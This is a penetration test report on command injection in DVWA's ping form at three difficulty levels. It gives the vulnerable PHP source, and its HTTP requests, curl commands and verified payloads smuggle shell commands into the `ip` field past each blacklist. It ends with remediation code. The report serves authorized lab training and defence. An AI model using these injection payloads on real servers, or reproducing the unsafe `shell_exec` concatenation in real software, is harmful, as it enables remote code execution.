# OS Command Injection – Penetration Test Report

**Target:** Damn Vulnerable Web Application (DVWA) v1.10 – Command Injection module
**Endpoint:** `http://127.0.0.1:8080/vulnerabilities/exec/`
**Scope:** Security levels `Low`, `Medium`, `High`
**Test date:** 2026-11-30
**Report version:** 1.0
**Classification:** Authorized local lab assessment

---

## Table of Contents

1. [Executive Summary](#1-executive-summary)
2. [Target & Environment Details](#2-target--environment-details)
3. [Methodology](#3-methodology)
4. [Findings & Technical Analysis by Security Level](#4-findings--technical-analysis-by-security-level)
   - [4.1 Low Level (`low.php`)](#41-low-level-lowphp)
   - [4.2 Medium Level (`medium.php`)](#42-medium-level-mediumphp)
   - [4.3 High Level (`high.php`)](#43-high-level-highphp)
5. [Root Cause Analysis](#5-root-cause-analysis)
6. [Remediation & Defensive Recommendations](#6-remediation--defensive-recommendations)
7. [Appendix A – Consolidated Test Matrix](#appendix-a--consolidated-test-matrix)
8. [Appendix B – Reproducibility](#appendix-b--reproducibility)
9. [Appendix C – Limitations & Evidence Notes](#appendix-c--limitations--evidence-notes)

---

## 1. Executive Summary

### 1.1 Overview

An OS Command Injection assessment was performed against the **Command Injection** module of Damn Vulnerable Web Application (DVWA) v1.10, running in a local Docker container. The module exposes a *"Ping a device"* form at `/vulnerabilities/exec/` that accepts an IP address/hostname via the `ip` parameter and executes the system `ping` command.

All three requested DVWA security levels — **Low**, **Medium**, and **High** — were assessed through a combination of black-box payload testing and white-box review of the corresponding server-side source files (`low.php`, `medium.php`, `high.php`).

### 1.2 Scope

| Item | Detail |
|---|---|
| Application | DVWA v1.10 *Development* |
| Module | Command Injection (`/vulnerabilities/exec/`) |
| Levels tested | Low, Medium, High |
| Authentication | Authenticated session (`admin`, default lab credentials) |
| Test type | Black-box exploitation + white-box source review |
| Environment | Authorized local Docker lab only |

### 1.3 Overall Risk Rating

| Rating | Value |
|---|---|
| **Overall risk** | **High** |
| **Representative CVSS v3.1** | **8.8 – High** |
| **Vector** | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` |

**Rating rationale:** A remote, authenticated user can inject arbitrary shell metacharacters into the `ip` parameter and execute operating-system commands in the context of the web server user (`www-data`). This yields full compromise of the application's confidentiality, integrity, and availability. The rating assumes a low-privileged authenticated user (`PR:L`) and no scope change (`S:U`). If the application were reachable without authentication, the same vulnerability would score **9.8 – Critical** (`PR:N`).

> **Important:** The DVWA "security level" is a deliberate teaching control, not a security boundary. A higher DVWA level increases payload obfuscation effort; it does **not** reduce the underlying business risk. All three levels were confirmed exploitable and therefore carry the same technical severity.

### 1.4 Key Takeaways

- **All three levels are vulnerable to OS command injection**, resulting in arbitrary command execution as `www-data`.
- **Low** has no filtering whatsoever: `127.0.0.1 && whoami` returns `www-data`.
- **Medium** blocks only `&&` and `;`, leaving `|`, a single `&`, and newline characters usable: `127.0.0.1 | whoami` returns `www-data`.
- **High** attempts a broader blacklist but still fails: `127.0.0.1|whoami` bypasses the `'| '` (pipe + space) rule because no space follows the pipe. A literal newline (`%0A`) also bypasses **all three levels**.
- **Root cause is architectural, not lexical:** user input is concatenated directly into a string passed to `shell_exec()`, which invokes a shell. Blacklist-based `str_replace()` cannot make this safe.
- The container limits the immediate blast radius, but the service is published on `0.0.0.0:8080`, and `www-data` can read application data and reach the container network.
- Remediation must use **strict allowlist validation** (e.g., `filter_var($target, FILTER_VALIDATE_IP)`) and **argument separation** (no shell), not additional blacklist entries.

### 1.5 Level Summary

| Level | Filter Mechanism | Example Bypass Payload | Observed Result | Risk |
|---|---|---|---|---|
| Low | None | `127.0.0.1 && whoami` | Ping output followed by `www-data` | **High (8.8)** |
| Medium | `str_replace` removes `&&`, `;` | `127.0.0.1 \| whoami` | `www-data` | **High (8.8)** |
| High | `trim()` + blacklist `&`, `;`, `'\| '`, `-`, `$`, `(`, `)`, `` ` ``, `\|\|` | `127.0.0.1\|whoami` | `www-data` | **High (8.8)** |

---

## 2. Target & Environment Details

### 2.1 Application and Network

| Property | Value |
|---|---|
| Application | Damn Vulnerable Web Application (DVWA) v1.10 *Development* |
| Base URL | `http://127.0.0.1:8080/` |
| Module | Command Injection |
| Endpoint | `/vulnerabilities/exec/` |
| Page function | *Ping a device* |
| HTTP method | `POST` |
| Form action | `#` |
| Parameters | `ip` (input), `Submit` (submit button) |
| Authentication | Required; `admin` / `password` (default lab credentials) |

The source files reviewed are located inside the container at:

```
/var/www/html/vulnerabilities/exec/source/low.php
/var/www/html/vulnerabilities/exec/source/medium.php
/var/www/html/vulnerabilities/exec/source/high.php
```

### 2.2 Container and Host

| Property | Value |
|---|---|
| Container name | `dvwa` |
| Container ID (short) | `f846b4569367` |
| Image | `vulnerables/web-dvwa:latest` |
| Image created | 2018-10-12 |
| Port mapping | `0.0.0.0:8080 -> 80/tcp` and `[::]:8080 -> 80/tcp` |
| Container hostname | `f846b4569367` |

### 2.3 Execution Context (Observed)

The following values were obtained by executing read-only commands through the confirmed injection point:

| Property | Observed Value |
|---|---|
| OS user | `www-data` |
| UID / GID | `uid=33(www-data) gid=33(www-data) groups=33(www-data)` |
| OS | `Debian GNU/Linux 9 (stretch)` |
| Kernel (reported in container) | `Linux f846b4569367 6.16.8+kali-amd64 #1 SMP PREEMPT_DYNAMIC Kali 6.16.8-1kali1 (2025-09-24) x86_64 GNU/Linux` |
| PHP (CLI) | `PHP 7.0.30-0+deb9u1 (cli) (built: Jun 14 2018 13:50:25) (NTS)` |
| Ping utility | `ping (GNU inetutils) 1.9.4` |
| Shell used by `shell_exec()` | `/bin/sh -c` (POSIX shell) |

> The container shares the host kernel; therefore `uname -a` reports the Kali host kernel rather than a container-specific kernel. This is expected Docker behaviour and is not itself a vulnerability.

### 2.4 Vulnerable Sink

All three levels use the same sink:

```php
$cmd = shell_exec( 'ping  -c 4 ' . $target );
```

`shell_exec()` executes its argument through a shell and returns the complete output as a string. Because `$target` is concatenated into the command string, any shell metacharacters in `$target` are interpreted by `/bin/sh`.

---

## 3. Methodology

### 3.1 Approach

The assessment combined two complementary techniques:

1. **Black-box payload testing** — submit candidate payloads through the web form and inspect the returned `<pre>` block for command output.
2. **White-box source review** — read `low.php`, `medium.php`, and `high.php` to confirm exactly which transformations are applied and why each bypass works.

Every reported result was reproduced against the live container. No result in this report is inferred or assumed.

### 3.2 Test Procedure

1. Authenticate to DVWA and establish a session.
2. Set the active security level via the `security` cookie (`low`, `medium`, `high`) and confirm the level using the page banner (`Security Level: <level>`).
3. Submit a benign baseline (`127.0.0.1`) to confirm normal ping behaviour.
4. Submit command-separator payloads (`&&`, `;`, `|`, `&`, newline).
5. Confirm execution context with `whoami` and `id`.
6. Attempt the same payloads at each level and record the exact transformation and output.
7. Review source code to explain each success and failure.
8. Derive remediation guidance from the confirmed root cause.

### 3.3 Tools

| Tool | Purpose |
|---|---|
| `curl` | Authenticated HTTP requests and payload delivery |
| Python 3 (stdlib `re`, `html`) | Extraction of `<pre>` output blocks from responses |
| `docker exec` | Source code review and environment enumeration |
| `grep` / `nl` | Exact source line references |

### 3.4 Safe Testing Boundaries

- Testing was performed **only** against the locally hosted, authorized DVWA container.
- Only **read-only, non-destructive** commands were executed: `whoami`, `id`, `uname -a`, `cat /etc/os-release`, `php -v`, `ping -V`.
- No reverse shells, persistence, privilege escalation, file modification, credential dumping, or outbound connections to third parties were attempted.
- No data was exfiltrated beyond the version/identity output reproduced in this report.

### 3.5 Evidence Handling

Command output was captured directly from HTTP responses. Where output ordering is affected by background execution (single `&`), the raw block is shown. Source code is quoted verbatim with line numbers from the container.

---

## 4. Findings & Technical Analysis by Security Level

### 4.1 Low Level (`low.php`)

#### 4.1.1 Summary

| Property | Value |
|---|---|
| Source file | `/var/www/html/vulnerabilities/exec/source/low.php` |
| Input handling | `$target = $_REQUEST['ip'];` |
| Validation | None |
| Sanitisation | None |
| Sink | `shell_exec('ping  -c 4 ' . $target)` |
| Status | **Vulnerable – confirmed** |
| Severity | **High** |
| CVSS v3.1 | **8.8** – `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` |

#### 4.1.2 Source Code Analysis

```php
 1  <?php
 2
 3  if( isset( $_POST[ 'Submit' ]  ) ) {
 4      // Get input
 5      $target = $_REQUEST[ 'ip' ];
 6
 7      // Determine OS and execute the ping command.
 8      if( stristr( php_uname( 's' ), 'Windows NT' ) ) {
 9          // Windows
10          $cmd = shell_exec( 'ping  ' . $target );
11      }
12      else {
13          // *nix
14          $cmd = shell_exec( 'ping  -c 4 ' . $target );
15      }
16
17      // Feedback for the end user
18      $html .= "<pre>{$cmd}</pre>";
19  }
20
21  ?>
```

The user-controlled value is assigned directly from `$_REQUEST['ip']` (line 5) and concatenated into `shell_exec()` (line 14) with **no validation, escaping, or filtering**. The value is treated as part of the shell command, so shell operators are honoured.

Although the input is read through `$_REQUEST`, execution is gated on `$_POST['Submit']` (line 3). A GET-only request was tested and produced no command output; the exploitable vector is the POST form.

#### 4.1.3 Exploitation

**Request:**

```http
POST /vulnerabilities/exec/ HTTP/1.1
Host: 127.0.0.1:8080
Cookie: PHPSESSID=<session-id>; security=low
Content-Type: application/x-www-form-urlencoded

ip=127.0.0.1+%26%26+whoami&Submit=Submit
```

**Payload:**

```text
127.0.0.1 && whoami
```

The shell executes:

```bash
ping -c 4 127.0.0.1 && whoami
```

**Observed response (verbatim excerpt):**

```html
<pre>PING 127.0.0.1 (127.0.0.1): 56 data bytes
64 bytes from 127.0.0.1: icmp_seq=0 ttl=64 time=0.063 ms
64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.100 ms
64 bytes from 127.0.0.1: icmp_seq=2 ttl=64 time=0.103 ms
64 bytes from 127.0.0.1: icmp_seq=3 ttl=64 time=0.327 ms
--- 127.0.0.1 ping statistics ---
4 packets transmitted, 4 packets received, 0% packet loss
round-trip min/avg/max/stddev = 0.063/0.148/0.327/0.104 ms
www-data
</pre>
```

The `www-data` line confirms arbitrary command execution in the web server's security context.

**Execution-context confirmation:**

```text
127.0.0.1 && id
```

Observed:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

#### 4.1.4 Additional Verified Payloads

| Payload | Result |
|---|---|
| `127.0.0.1 && whoami` | `www-data` |
| `127.0.0.1 ; whoami` | `www-data` |
| `127.0.0.1 \| whoami` | `www-data` |
| `127.0.0.1\|whoami` | `www-data` |
| `127.0.0.1 & whoami` | `www-data` (interleaved with ping output) |
| `127.0.0.1\|id` | `uid=33(www-data) gid=33(www-data) groups=33(www-data)` |
| `127.0.0.1` + newline + `whoami` | `www-data` |

#### 4.1.5 Impact & Severity

An attacker can execute arbitrary commands as `www-data`. Verified impact includes disclosure of system identity, OS version, and installed PHP version; by extension, the same primitive permits reading application configuration and database credentials, modifying web content, establishing persistence, and pivoting to reachable network services.

- **Confidentiality:** High — arbitrary file and configuration read access as `www-data`.
- **Integrity:** High — arbitrary file/content modification within the web root and writable paths.
- **Availability:** High — process termination, resource exhaustion, or service disruption.
- **Severity:** **High (CVSS 8.8)**.

---

### 4.2 Medium Level (`medium.php`)

#### 4.2.1 Summary

| Property | Value |
|---|---|
| Source file | `/var/www/html/vulnerabilities/exec/source/medium.php` |
| Input handling | `$target = $_REQUEST['ip'];` |
| Filter | `str_replace` removes `&&` and `;` |
| Bypass | `\|`, single `&`, newline |
| Sink | `shell_exec('ping  -c 4 ' . $target)` |
| Status | **Vulnerable – confirmed** |
| Severity | **High** |
| CVSS v3.1 | **8.8** – `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` |

#### 4.2.2 Source Code Analysis

```php
 1  <?php
 2
 3  if( isset( $_POST[ 'Submit' ]  ) ) {
 4      // Get input
 5      $target = $_REQUEST[ 'ip' ];
 6
 7      // Set blacklist
 8      $substitutions = array(
 9          '&&' => '',
10          ';'  => '',
11      );
12
13      // Remove any of the charactars in the array (blacklist).
14      $target = str_replace( array_keys( $substitutions ), $substitutions, $target );
15
16      // Determine OS and execute the ping command.
17      if( stristr( php_uname( 's' ), 'Windows NT' ) ) {
18          // Windows
19          $cmd = shell_exec( 'ping  ' . $target );
20      }
21      else {
22          // *nix
23          $cmd = shell_exec( 'ping  -c 4 ' . $target );
24      }
25
26      // Feedback for the end user
27      $html .= "<pre>{$cmd}</pre>";
28  }
29
30  ?>
```

The blacklist is limited to two sequences:

| Removed token | Effect |
|---|---|
| `&&` | Blocks the most common AND-list separator |
| `;` | Blocks command sequencing |

The filter is a **literal string replacement**. It does not understand shell grammar, quoting, whitespace, or alternative operators. Any metacharacter not listed survives and is interpreted by `/bin/sh`.

Critically, a **single `&`** (shell background operator) is not filtered, because only the two-character sequence `&&` is listed. Likewise, `|` (pipeline) and literal newline (`0x0A`) are not filtered.

#### 4.2.3 Bypass Details

**Request:**

```http
POST /vulnerabilities/exec/ HTTP/1.1
Host: 127.0.0.1:8080
Cookie: PHPSESSID=<session-id>; security=medium
Content-Type: application/x-www-form-urlencoded

ip=127.0.0.1+%7C+whoami&Submit=Submit
```

**Payload:**

```text
127.0.0.1 | whoami
```

The shell executes:

```bash
ping -c 4 127.0.0.1 | whoami
```

The pipeline's standard input comes from `ping`, but `whoami` ignores input and writes its output to the response.

**Observed response (verbatim excerpt):**

```html
<pre>www-data
</pre>
```

**Why the intended filter fails — verified transformations:**

| Submitted payload | After `str_replace` | Executed by shell | Result |
|---|---|---|---|
| `127.0.0.1 && whoami` | `127.0.0.1  whoami` | `ping -c 4 127.0.0.1  whoami` | Ping only; `whoami` not executed |
| `127.0.0.1 ; whoami` | `127.0.0.1  whoami` | `ping -c 4 127.0.0.1  whoami` | Ping only; `whoami` not executed |
| `127.0.0.1 \| whoami` | `127.0.0.1 \| whoami` (unchanged) | `ping -c 4 127.0.0.1 \| whoami` | `www-data` |
| `127.0.0.1 & whoami` | `127.0.0.1 & whoami` (unchanged) | Background `ping`, then `whoami` | `www-data` (interleaved) |
| `127.0.0.1` + newline + `whoami` | Unchanged | Two commands | `www-data` |

**Verified single-ampersand bypass (raw output):**

```html
<pre>PING 127.0.0.1 (127.0.0.1): 56 data bytes
64 bytes from 127.0.0.1: icmp_seq=0 ttl=64 time=0.056 ms
www-data
64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.081 ms
64 bytes from 127.0.0.1: icmp_seq=2 ttl=64 time=0.074 ms
64 bytes from 127.0.0.1: icmp_seq=3 ttl=64 time=0.096 ms
--- 127.0.0.1 ping statistics ---
4 packets transmitted, 4 packets received, 0% packet loss
round-trip min/avg/max/stddev = 0.056/0.077/0.096/0.000 ms
</pre>
```

The interleaved `www-data` line demonstrates that `whoami` ran concurrently with the backgrounded ping.

#### 4.2.4 Impact & Severity

The Medium filter raises the payload requirement only marginally. The attacker still achieves the same arbitrary command execution as Low, using `|`, `&`, or a newline. No reduction in impact was observed.

- **Confidentiality:** High
- **Integrity:** High
- **Availability:** High
- **Severity:** **High (CVSS 8.8)**

---

### 4.3 High Level (`high.php`)

#### 4.3.1 Summary

| Property | Value |
|---|---|
| Source file | `/var/www/html/vulnerabilities/exec/source/high.php` |
| Input handling | `$target = trim($_REQUEST['ip']);` |
| Filter | Blacklist array: `&`, `;`, `'\| '`, `-`, `$`, `(`, `)`, `` ` ``, `\|\|` |
| Bypass | `\|` without trailing space; newline |
| Sink | `shell_exec('ping  -c 4 ' . $target)` |
| Status | **Vulnerable – confirmed** |
| Severity | **High** |
| CVSS v3.1 | **8.8** – `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` |

#### 4.3.2 Source Code Analysis

```php
 1  <?php
 2
 3  if( isset( $_POST[ 'Submit' ]  ) ) {
 4      // Get input
 5      $target = trim($_REQUEST[ 'ip' ]);
 6
 7      // Set blacklist
 8      $substitutions = array(
 9          '&'  => '',
10          ';'  => '',
11          '| ' => '',
12          '-'  => '',
13          '$'  => '',
14          '('  => '',
15          ')'  => '',
16          '`'  => '',
17          '||' => '',
18      );
19
20      // Remove any of the charactars in the array (blacklist).
21      $target = str_replace( array_keys( $substitutions ), $substitutions, $target );
22
23      // Determine OS and execute the ping command.
24      if( stristr( php_uname( 's' ), 'Windows NT' ) ) {
25          // Windows
26          $cmd = shell_exec( 'ping  ' . $target );
27      }
28      else {
29          // *nix
30          $cmd = shell_exec( 'ping  -c 4 ' . $target );
31      }
32
33      // Feedback for the end user
34      $html .= "<pre>{$cmd}</pre>";
35  }
36
37  ?>
```

The High level applies `trim()` and then a nine-entry blacklist. The entries are **literal strings**, not shell tokens:

| Entry | Intended to block | Weakness |
|---|---|---|
| `&` | Background / AND operators | Also removes individual `&`; `&&` is removed as two characters |
| `;` | Command sequencing | No alternative separators blocked |
| `'\| '` | Pipe followed by a space | **Requires a literal trailing space**; `\|whoami` survives |
| `-` | Option injection | Does not block command execution |
| `$` | Variable / command substitution | Does not block metacharacter separators |
| `(` `)` | Subshell / function syntax | Does not block separators |
| `` ` `` | Backtick substitution | Does not block separators |
| `\|\|` | OR-list | Does not address the unspaced single pipe; order-dependent relative to `'\| '` |

Two structural flaws are immediately visible:

1. **The pipe rule is whitespace-dependent.** `'| '` matches only a pipe followed by a space. A pipe immediately followed by a command character (`|whoami`) is not removed.
2. **Newline is not filtered.** `\n` is a valid shell command separator on POSIX systems and survives every entry in the blacklist.

Additionally, blacklist order matters: `&` is replaced before `||`, and `'| '` before `||`, producing inconsistent transformations for mixed payloads.

#### 4.3.3 Bypass Details

**Request:**

```http
POST /vulnerabilities/exec/ HTTP/1.1
Host: 127.0.0.1:8080
Cookie: PHPSESSID=<session-id>; security=high
Content-Type: application/x-www-form-urlencoded

ip=127.0.0.1%7Cwhoami&Submit=Submit
```

**Payload:**

```text
127.0.0.1|whoami
```

The shell executes:

```bash
ping -c 4 127.0.0.1|whoami
```

**Observed response (verbatim):**

```html
<pre>www-data
</pre>
```

**Why the filter fails — verified transformations:**

| Submitted payload | After `trim` + `str_replace` | Executed by shell | Result |
|---|---|---|---|
| `127.0.0.1 && whoami` | `127.0.0.1  whoami` | `ping -c 4 127.0.0.1  whoami` | Ping only |
| `127.0.0.1 ; whoami` | `127.0.0.1  whoami` | `ping -c 4 127.0.0.1  whoami` | Ping only |
| `127.0.0.1 \| whoami` | `127.0.0.1 whoami` (`'\| '` removed) | `ping -c 4 127.0.0.1 whoami` | Ping only |
| `127.0.0.1\|whoami` | `127.0.0.1\|whoami` (unchanged) | `ping -c 4 127.0.0.1\|whoami` | `www-data` |
| `127.0.0.1\|\|whoami` | `127.0.0.1whoami` (`\|\|` removed) | `ping -c 4 127.0.0.1whoami` | Empty response (invalid host) |
| `127.0.0.1 & whoami` | `127.0.0.1  whoami` | `ping -c 4 127.0.0.1  whoami` | Ping only |
| `127.0.0.1` + newline + `whoami` | Unchanged | Two commands | `www-data` |
| `127.0.0.1\|id` | Unchanged | `ping -c 4 127.0.0.1\|id` | `uid=33(www-data) ...` |

**Verified arbitrary-command output:**

```text
127.0.0.1|id
```

Observed:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**Newline bypass (all levels, including High):**

```text
127.0.0.1
whoami
```

Observed at Low, Medium, and High:

```text
www-data
```

The newline is never removed by any of the three implementations, so even the most restrictive level is bypassable without any knowledge of the blacklist.

#### 4.3.4 Impact & Severity

High provides no meaningful protection. It blocks some familiar payloads (`&&`, `;`, spaced pipe, `||`, command substitution) but leaves the same arbitrary-command primitive available through an unspaced pipe or a newline. The attacker's capability is identical to Low: execute commands as `www-data`.

- **Confidentiality:** High
- **Integrity:** High
- **Availability:** High
- **Severity:** **High (CVSS 8.8)**

---

## 5. Root Cause Analysis

### 5.1 Direct Concatenation of Data into Code

The fundamental defect is that untrusted input and shell syntax occupy the same string:

```php
$cmd = shell_exec( 'ping  -c 4 ' . $target );
```

`shell_exec()` invokes a shell (`/bin/sh -c`). The shell parses the complete string **after** PHP has concatenated it. There is no boundary between the intended command (`ping -c 4`) and the user's data (`$target`). Any metacharacter in `$target` — `;`, `&`, `&&`, `|`, `||`, newline, `$()`, backticks, redirections — is therefore interpreted as shell syntax.

This is a **data-to-code confusion** problem. It cannot be fixed by inspecting individual characters; it must be fixed by keeping data out of the command language.

### 5.2 Why Blacklist-Based Replacement Fails

Blacklisting is structurally unable to secure a shell command:

| Weakness | Explanation |
|---|---|
| **Incomplete by construction** | POSIX shells recognise many separators and substitution forms: `;`, `&`, `&&`, `\|`, `\|\|`, newline, `$()`, backticks, `<()`, `>()`, redirections. A list must be exhaustive and remain exhaustive across shells and versions. |
| **Context blindness** | `str_replace` operates on raw characters. It does not know whether a character is quoted, escaped, inside a comment, or part of an argument. |
| **Whitespace sensitivity** | High's `'\| '` only matches a pipe followed by a space; `\|whoami` bypasses it. |
| **Order dependence** | Multi-pass replacement can create new tokens or remove intended protections; the order of `&`, `'\| '`, and `\|\|` matters. |
| **Encoding and transport variants** | URL encoding, double encoding, Unicode, and alternate line endings can change what reaches the filter. |
| **Newline omission** | A literal newline is a command separator and is absent from all three blacklists. |
| **Maintenance fragility** | Each new bypass requires another patch; the design remains one missed token away from RCE. |

The Medium and High results empirically demonstrate this: adding `&&` and `;` (Medium) merely pushed the attack to `|` and `&`; adding `&`, `;`, spaced `|`, `-`, `$`, parentheses, backticks, and `||` (High) merely pushed it to the unspaced pipe and newline.

### 5.3 Unsafe Use of `shell_exec()`

`shell_exec()` is inherently dangerous with any user-influenced data because it:

- invokes a shell interpreter;
- returns output directly to the response (verbose feedback aids exploitation);
- provides no argument separation or automatic escaping;
- runs with the privileges of the web server process (`www-data`).

Even a "validated" value can be dangerous if validation is incomplete or if the value is later reused in a different context.

### 5.4 Contributing Factors

- **Excessive privileges:** The web process runs as `www-data`, which can read the application and configuration files.
- **Verbose output:** Command output is rendered back to the user, giving immediate confirmation and reconnaissance.
- **Default credentials:** The lab uses `admin` / `password`, making it trivial for any reachable user to authenticate and reach the module.
- **EOL platform:** PHP 7.0 and Debian 9 are end-of-life; unpatched dependencies increase the impact of any foothold.
- **Network exposure:** The container is published on `0.0.0.0:8080`, so the vulnerable service is reachable from the host network, not only from localhost.

---

## 6. Remediation & Defensive Recommendations

### 6.1 Primary Fix: Strict Allowlist Validation

For a ping utility, the input should be an IP address and nothing else. Validate the **entire** value against the expected format and reject anything that does not match:

```php
<?php
$target = $_POST['ip'] ?? '';

// Accept only valid IPv4/IPv6 addresses.
if (filter_var($target, FILTER_VALIDATE_IP) === false) {
    http_response_code(400);
    exit('Invalid IP address.');
}

// Safe: the value is now constrained to an IP literal.
$cmd = '/bin/ping -c 4 ' . escapeshellarg($target) . ' 2>&1';
$output = shell_exec($cmd);
```

Key points:

- `filter_var(..., FILTER_VALIDATE_IP)` accepts only syntactically valid IP addresses; it rejects hostnames and all shell metacharacters.
- Validation is performed on the **complete** input, not by removing characters.
- `escapeshellarg()` provides defence in depth, but it is **not** a substitute for validation.
- If hostnames must be supported, use a strict hostname allowlist or a dedicated resolver/library, not a blacklist.

### 6.2 Preferred Fix: Avoid the Shell Entirely

Use an API that passes arguments as an array, so no shell parses the input:

```php
<?php
$target = $_POST['ip'] ?? '';

if (filter_var($target, FILTER_VALIDATE_IP) === false) {
    http_response_code(400);
    exit('Invalid IP address.');
}

$descriptors = [
    1 => ['pipe', 'w'],
    2 => ['pipe', 'w'],
];

$process = proc_open(
    ['/bin/ping', '-c', '4', $target],
    $descriptors,
    $pipes
);

if (!is_resource($process)) {
    http_response_code(500);
    exit('Unable to run ping.');
}

$stdout = stream_get_contents($pipes[1]);
$stderr = stream_get_contents($pipes[2]);
fclose($pipes[1]);
fclose($pipes[2]);
$exitCode = proc_close($process);
```

With an argument array, shell metacharacters in `$target` have no special meaning. The same principle applies to `Symfony Process`, `execve`-style wrappers, or language-native networking APIs that do not spawn a process at all.

### 6.3 If a Shell Must Be Used

When legacy constraints require a shell:

1. Use a **fixed, absolute binary path** (`/bin/ping`), not a PATH lookup.
2. Validate the input with a strict allowlist first.
3. Wrap every dynamic argument in `escapeshellarg()`.
4. Avoid user-controlled options; place fixed options before the argument.
5. Never interpolate user input into a string that also contains shell operators.
6. Capture and log errors server-side; do not render raw command output to the user.

Example:

```php
$safeTarget = escapeshellarg($target); // defence in depth only
$cmd = '/bin/ping -c 4 ' . $safeTarget . ' 2>&1';
```

### 6.4 Defence in Depth

| Control | Recommendation |
|---|---|
| **Least privilege** | Run the web service as a dedicated, unprivileged user with no shell; restrict read access to application files and secrets. |
| **Container hardening** | Read-only root filesystem, dropped Linux capabilities, `no-new-privileges`, seccomp/AppArmor profiles, and restricted egress. |
| **Disable dangerous functions** | In `php.ini`, set `disable_functions = shell_exec,exec,system,passthru,popen,proc_open` where the application does not require them. |
| **Output handling** | Do not return raw command output; return a generic success/failure message and log details server-side. |
| **Authentication** | Remove default credentials; enforce strong passwords and MFA where appropriate. |
| **Patch management** | Upgrade from EOL PHP 7.0 / Debian 9 to supported versions. |
| **WAF / monitoring** | Deploy virtual patching and alert on shell metacharacters in `ip`-type parameters; treat WAF as a compensating control, not the primary fix. |
| **Rate limiting & logging** | Rate-limit the endpoint and log anomalous payloads for detection. |
| **Network exposure** | Bind lab services to `127.0.0.1` only; do not publish DVWA on `0.0.0.0`. |

### 6.5 Verification Tests After Remediation

After implementing the fix, verify:

| Test | Expected Result |
|---|---|
| `127.0.0.1` | Normal ping output (or a safe summary) |
| `127.0.0.1 && whoami` | HTTP 400; no command execution |
| `127.0.0.1; id` | HTTP 400; no command execution |
| `127.0.0.1 \| whoami` | HTTP 400; no command execution |
| `127.0.0.1\|whoami` | HTTP 400; no command execution |
| `127.0.0.1` + newline + `whoami` | HTTP 400; no command execution |
| `$(whoami)` / `` `whoami` `` | HTTP 400; no command execution |
| Valid IPv6 address | Accepted and handled safely |

### 6.6 Comparison Table (Low / Medium / High)

| Level | Filter Mechanism | Example Bypass Payload | Observed Result | Risk |
|---|---|---|---|---|
| **Low** | None; `$_REQUEST['ip']` concatenated directly into `shell_exec()` | `127.0.0.1 && whoami` | Ping output plus `www-data` | **High (8.8)** |
| **Medium** | `str_replace` blacklist removes `&&` and `;` only | `127.0.0.1 \| whoami` (also `&` and newline) | `www-data` | **High (8.8)** |
| **High** | `trim()` + `str_replace` blacklist removes `&`, `;`, `'\| '`, `-`, `$`, `(`, `)`, `` ` ``, `\|\|` | `127.0.0.1\|whoami` (no space after pipe); newline also works | `www-data` | **High (8.8)** |

> In Markdown tables, the pipe character inside payloads is escaped as `\|`; the actual payload contains a literal `|`.

---

## Appendix A – Consolidated Test Matrix

All rows were executed against the live container on 2026-11-30. `RCE` means the injected command's output appeared in the response; `Blocked` means only ping output (or a ping error) was returned.

| # | Payload | Low | Medium | High |
|---|---|---|---|---|
| 1 | `127.0.0.1` (baseline) | Ping output | Ping output | Ping output |
| 2 | `127.0.0.1 && whoami` | **RCE** – `www-data` | Blocked | Blocked |
| 3 | `127.0.0.1 ; whoami` | **RCE** – `www-data` | Blocked | Blocked |
| 4 | `127.0.0.1 \| whoami` | **RCE** – `www-data` | **RCE** – `www-data` | Blocked |
| 5 | `127.0.0.1\|whoami` | **RCE** – `www-data` | **RCE** – `www-data` | **RCE** – `www-data` |
| 6 | `127.0.0.1 & whoami` | **RCE** – `www-data` | **RCE** – `www-data` | Blocked |
| 7 | `127.0.0.1\|id` | **RCE** – `uid=33(www-data) ...` | **RCE** – `uid=33(www-data) ...` | **RCE** – `uid=33(www-data) ...` |
| 8 | `127.0.0.1` + newline + `whoami` | **RCE** – `www-data` | **RCE** – `www-data` | **RCE** – `www-data` |
| 9 | `127.0.0.1\|\|whoami` | Blocked | Blocked | Blocked |

**Notes:**

- Row 6 produces interleaved output because `&` backgrounds the ping process; the raw block is reproduced in §4.2.3.
- Row 9 is an OR-list, but `ping 127.0.0.1` succeeds (exit code 0), so `whoami` is short-circuited and never runs at Low or Medium. At High, the `||` entry removes both pipes, leaving the invalid host `127.0.0.1whoami`, and the response is empty. This row is therefore not a usable bypass, despite the pipes surviving the Medium filter.
- GET-only requests with `Submit` in the query string produced no output at any level because execution is gated on `$_POST['Submit']`.

---

## Appendix B – Reproducibility

### B.1 Environment

```bash
docker ps --format '{{.Names}}\t{{.Image}}\t{{.Ports}}'
# dvwa    vulnerables/web-dvwa    0.0.0.0:8080->80/tcp, [::]:8080->80/tcp
```

### B.2 Source Review

```bash
docker exec dvwa nl -ba /var/www/html/vulnerabilities/exec/source/low.php
docker exec dvwa nl -ba /var/www/html/vulnerabilities/exec/source/medium.php
docker exec dvwa nl -ba /var/www/html/vulnerabilities/exec/source/high.php
```

### B.3 Representative Request

```bash
# Login first, then set the desired level in the cookie jar.
curl -s -b cookies.txt \
  --data-urlencode 'ip=127.0.0.1|whoami' \
  --data-urlencode 'Submit=Submit' \
  http://127.0.0.1:8080/vulnerabilities/exec/
```

### B.4 Level Selection

The active level can be confirmed from the page banner:

```text
Username: admin    Security Level: high    PHPIDS: disabled
```

Set the `security` cookie to `low`, `medium`, or `high` before each test batch.

---

## Appendix C – Limitations & Evidence Notes

1. **Single target instance.** Results are specific to `vulnerables/web-dvwa:latest` (image built 2018-10-12) running on the observed Docker host. Other DVWA versions or patched forks may differ.
2. **No post-exploitation.** Only read-only enumeration commands were executed. Persistence, privilege escalation, lateral movement, and data exfiltration were intentionally not tested.
3. **CVSS assumptions.** The 8.8 score assumes network reachability, low attack complexity, an authenticated low-privileged user, no user interaction, and unchanged scope. If authentication is bypassed or default credentials are reachable by an unauthenticated attacker, the effective score becomes 9.8 (Critical).
4. **PHP version evidence.** `php -v` was executed via the injection point and reports the CLI SAPI. The web SAPI version was not independently queried; both are expected to come from the same image.
5. **Kernel evidence.** `uname -a` reports the host kernel because containers share the host kernel. This is normal and does not indicate a container escape.
